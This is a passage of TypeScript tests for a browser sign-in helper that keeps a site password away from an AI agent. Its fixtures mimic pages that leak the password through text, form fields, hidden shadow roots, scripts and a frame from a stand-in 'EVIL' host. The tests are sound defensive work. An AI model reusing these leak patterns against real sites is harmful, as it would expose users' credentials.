      const lease = x.browser.tabs.view(tab);
      await assert.rejects(x.browser.snapshot(lease), codeIs('lease_limit'));
      await assert.rejects(x.browser.screenshot(lease), codeIs('lease_limit'));
      isDark &&=
        pcs.shown(COMPUTER) === null && (await pcs.target(COMPUTER, tab.id, { x: 50, y: 20 })) === null;
      isDark &&= !(await pcs.allowed(COMPUTER, 'challenge', { at: tab.id, signed: true }));
      const { url, title } = x.browser.tabs.view(tab);
      seen.push(when, url, title);
      // "Done" of the owner, or a run that asks again, says nothing while code is at it.
      for (const by of ['owner', 'run'] as const)
        assert.equal(await x.browser.challenges.look(tab.id, { asked: by }), false, by);
    };
    // The site answers slowly, and meanwhile everything that can look does.
    x.web.set(`${HOST}/session`, async (_n, r) => {
      const answer = session(r);
      await look('while the site answers');
      return answer;
    });
    const asked = async (): Promise<Released> => {
      assert.equal(tab.hold, 'fill', 'dark before the value is there');
      await look('before the value');
      return login();
    };
    const watching = watch();
    const done = await run(tab, { release: asked });
    isOn = false;
    await watching;
    assert.ok(shown === undefined || shown === `${SITE}/`, shown);
    assert.equal(reasonOf(done), 'ok');
    assert.equal(isDark, true, 'no view, no name and no input');
    assert.deepEqual(
      new Set(seen),
      new Set(['before the value', 'while the site answers', `${SITE}/login`, '']),
    );
    assert.notEqual(pcs.shown(COMPUTER), null, 'the owner sees it again');
  });

  test('fill.one_at_a_time: another run waits for the account while a login is typed there', async () => {
    const { tab } = await waiting();
    const other = await x.p.atWork();
    const second = x.call(other, 'sign_in', { op: 'sign_in', account }).then(
      () => 'went on',
      () => 'ended',
    );
    const waits = async (): Promise<void> => {
      const seen = await Promise.race([second, new Promise((r) => setTimeout(r, 500, 'waits'))]);
      assert.equal(seen, 'waits');
      assert.notEqual(x.browser.line(other.run.id), null, 'it has its place in the line');
    };
    x.web.set(`${HOST}/session`, async (_n, r) => {
      await waits();
      return session(r);
    });
    assert.equal(reasonOf(await run(tab)), 'ok');
    assert.equal(x.web.asked.filter((a) => a.path === '/session').length, 1);
    await x.clear();
    await second;
    await other.end();
  });

  test('fill.cover: a site that shows the password on every page ends with an empty one', async () => {
    x.web.set(`${HOST}/`, () => ({ body: `<h1>Hello ${PASSWORD.replace('&', '&amp;')}</h1>` }));
    const { call, tab } = await waiting();
    assert.equal(reasonOf(await run(tab)), 'ok');
    assert.equal(tab.page?.url, 'about:blank');
    const next = await x.goOn(w, call, 'answer');
    assert.deepEqual([said(next)['ok'], tab.page.url], [true, 'about:blank']);
    isClean(words(next) + kept());
  });

  test('fill.cover_frames: nor is it told by a frame of somebody else, a field, a closed part or a script', async () => {
    const told = PASSWORD.replace('&', '&amp;');
    x.web.set(`${EVIL}/leak`, { body: `<p>${told}</p>` });
    const pages: Record<string, string> = {
      frame: `<iframe src="https://${EVIL}/leak"></iframe>`,
      field: `<input value="${told}">`,
      part: `<div><template shadowrootmode=closed><p>${told}</p></template></div>`,
      pieces: `<p>${[...PASSWORD].map((c) => `<b>${c.replace('&', '&amp;')}</b>`).join('')}</p>`,
      script: `<script>const was = ${JSON.stringify(PASSWORD)};</script>`,
    };
    for (const [name, body] of Object.entries(pages)) {
      isIn = false;
      x.web.set(`${HOST}/`, { body: `<h1>Hello</h1>${body}` });
      const { tab } = await waiting();
      assert.equal(reasonOf(await run(tab)), 'ok', name);
      assert.equal(tab.page?.url, 'about:blank', name);
      await nextRun();
      x.p.tx((t) => t.prepare("UPDATE accounts SET state = 'needs_sign_in' WHERE id = ?").run([account]));
    }
  });

  test('fill.covered_page: the bot gets the page that was looked at, and not the one that took its place', async () => {
    let loads = 0;
    x.web.set(`${HOST}/`, () => ({
      body: loads++ === 0 ? '<h1>Hello</h1>' : `<h1>Your password is ${PASSWORD.replace('&', '&amp;')}</h1>`,
    }));
    const { call, tab } = await waiting();
    assert.equal(reasonOf(await run(tab)), 'ok');
    assert.deepEqual([loads, tab.page?.url], [1, `${SITE}/`]);
    await tab.page?.page.reload();
    assert.equal(loads, 2);
    const next = await x.goOn(w, call, 'answer');
    assert.equal(tab.page?.url, 'about:blank');
    isClean(words(next) + kept());
  });

  test('fill.cover_goes_on: a page that went on by itself after it was looked at is not the one that the bot gets', async () => {
    const told = `<h1>Your password is ${PASSWORD.replace('&', '&amp;')}</h1>`;
    x.web.set(`${HOST}/told`, { body: told });
    const { call, tab } = await waiting();
    // Right after the look at what Chrome holds of it, which finds nothing.
    const looks = mock.method(LoginPage.prototype, 'everything', async function (this: LoginPage) {
      looks.mock.restore();
      const held = await this.everything();
      await tab.page?.page.goto(`${SITE}/told`);
      return held;
    });
    assert.equal(reasonOf(await run(tab)), 'ok');
    assert.equal(looks.mock.callCount(), 1);
    assert.equal(tab.page?.url, 'about:blank');
    const next = await x.goOn(w, call, 'answer');
    isClean(words(next) + kept());
  });

  test('fill.last_look: a page that goes on while its way back is forgotten is not the one that the bot gets', async () => {
    const told = `<h1>Your password is ${PASSWORD.replace('&', '&amp;')}</h1>`;
    x.web.set(`${HOST}/told`, { body: told });
    const { call, tab } = await waiting();
    assert.equal(reasonOf(await run(tab)), 'ok');
    assert.equal(tab.page?.url, `${SITE}/`);
    const forgets = mock.method(LoginPage.prototype, 'forgetWay', async function (this: LoginPage) {
      forgets.mock.restore();
      await this.forgetWay();
      await tab.page?.page.goto(`${SITE}/told`);
    });
    const next = await x.goOn(w, call, 'answer');
    assert.equal(forgets.mock.callCount(), 1);
    assert.equal(tab.page.url, 'about:blank');
    isClean(words(next) + kept());
  });

  test('fill.no_cover: when nobody can say what stands there, the tab is closed and nothing is promised', async () => {
    const { tab } = await waiting();
    const { browser } = x;
    const cover = browser.cover.bind(browser);
    browser.cover = () => Promise.reject(new Error('Chrome does not answer'));
    try {
      assert.equal(reasonOf(await run(tab)), 'unconfirmed');
    } finally {
      browser.cover = cover;
    }
    assert.ok(!browser.tabs.all.includes(tab));
    isWiped();
  });

  test('fill.traced: nobody signs in while each message to the browser is written down', async () => {
    const { tab } = await waiting();
    const before = process.env['DEBUG'];
    process.env['DEBUG'] = 'pw:protocol';
    try {
      assert.deepEqual(await fill.open(tab, siteOf(tab)), { why: 'unsafe_page' });
      assert.equal(reasonOf(await run(tab)), 'unsafe_page');
    } finally {
      if (before === undefined) delete process.env['DEBUG'];
      else process.env['DEBUG'] = before;
    }
    await untouched(tab);
  });

  test('fill.broken: what breaks in the middle leaves no value and no dark tab', async () => {
    const { tab } = await waiting();
    await assert.rejects(
      run(tab, { release: () => Promise.reject(new Error(`no ${PASSWORD}`)) }),
      (e: Error) => {
        isClean(e.message);
        return true;
      },
    );
    await untouched(tab);
    assert.equal(
      reasonOf(await run(tab, { release: () => Promise.resolve({ refused: 'expired' }) })),
      'expired',
    );
    // The site ends the line in the middle of the answer.
    x.web.set(`${HOST}/session`, { stall: 'cut' });
    assert.equal(reasonOf(await run(tab)), 'unconfirmed');
    isWiped();
    assert.equal(tab.hold, 'owner_sign_in');
    assert.equal(await tab.page?.holdsPassword(), false);
    // The owner has the whole browser: nothing begins.
    x.browser.freeze(SPACE, true);
    given = [];
    assert.equal(reasonOf(await run(tab)), 'unsafe_page');
    x.browser.freeze(SPACE, false);
    assert.equal(given.length, 0);
  });

  test('signins.whole: from the tap on the card to the page, with the helper between', async () => {
    const stage = new FakeStage();
    const calls: Record<string, (p: never) => unknown> = {
      'cred.stage_begin': (p) => stage.begin(p),
      'cred.stage_put': (p) => stage.put(p),
      'cred.stage_seal': (p) => stage.seal(p),
      'cred.release_for_fill': (p) => stage.release(p),
      'cred.stage_drop': (p) => stage.drop(p),
    };
    const { browser } = x;
    const signIns = new SignIns({
      ...{ clock: x.p.clock, log: x.p.f.log, store: () => x.p.f.store ?? assert.fail('no store'), fill },
      helper: () =>
        ({ call: (m: string, p: never) => Promise.resolve(calls[m]?.(p)) }) as unknown as Pick<
          Helper,
          'call'
        >,
      audit: () => x.p.port('audit'),
      tabOf: (card) => browser.tabs.all.find((o) => o.id === browser.challenges.ofCard(card)) ?? null,
      siteOf: (tab) => browser.siteOf(tab),
      lighten: (tab, { back }) => {
        browser.lighten(tab, back);
      },
      signedIn: (t, tab) => {
        browser.challenges.signedIn(t, tab.id);
      },
      claim: (t, seen) => browser.sites.claim(t, seen),
      refused: (t, id) => {
        browser.sites.refused(t, id);
      },
    });
    const { call, tab } = await waiting();
    const card = String(
      x.p.read((r) => r.prepare("SELECT id FROM cards WHERE kind = 'sign_in' AND state = 'open'").get())?.[
        'id'
      ],
    );
    await tab.page?.page.goto(`${SITE}/login?next=canary-place#x`);
    const a = await signIns.begin(account, card, 'sheet', DEVICE);
    assert.deepEqual([a.address, a.isNew], [`${SITE}/login`, true], 'without what else stood in the address');
    assert.equal(x.p.port('browserComputers').shown(COMPUTER), null, 'nobody watches while the owner types');
    await signIns.put(a.stageId, 'username', NAME, DEVICE);
    const { token = '' } = await signIns.put(a.stageId, 'password', PASSWORD, DEVICE);
    const body = {
      ...{ v: 1 as const, kind: 'site_fill' as const, expiresAt: x.p.clock.now() + 60_000, epoch: 0 },
      ...{
        deviceId: DEVICE,
        nonce: 'n',
        account,
        address: a.address,
        attempt: a.attempt,
        token,
        keep: false,
      },
    };
    const signed = { body: canonicalJson(body), keyId: 'k', signature: 's' };
    const id = x.p.tx((t) => signIns.accept(t, account, body, signed, DEVICE));
    await signIns.run(id);
    assert.deepEqual(signIns.answer(id), { ok: true, words: 'You are signed in.' });
    const next = await x.goOn(w, call, 'answer');
    assert.equal(next.isError ?? false, false, words(next));
    assert.equal(stage.stages.size, 0);
    isClean(kept() + words(next));
  });
});
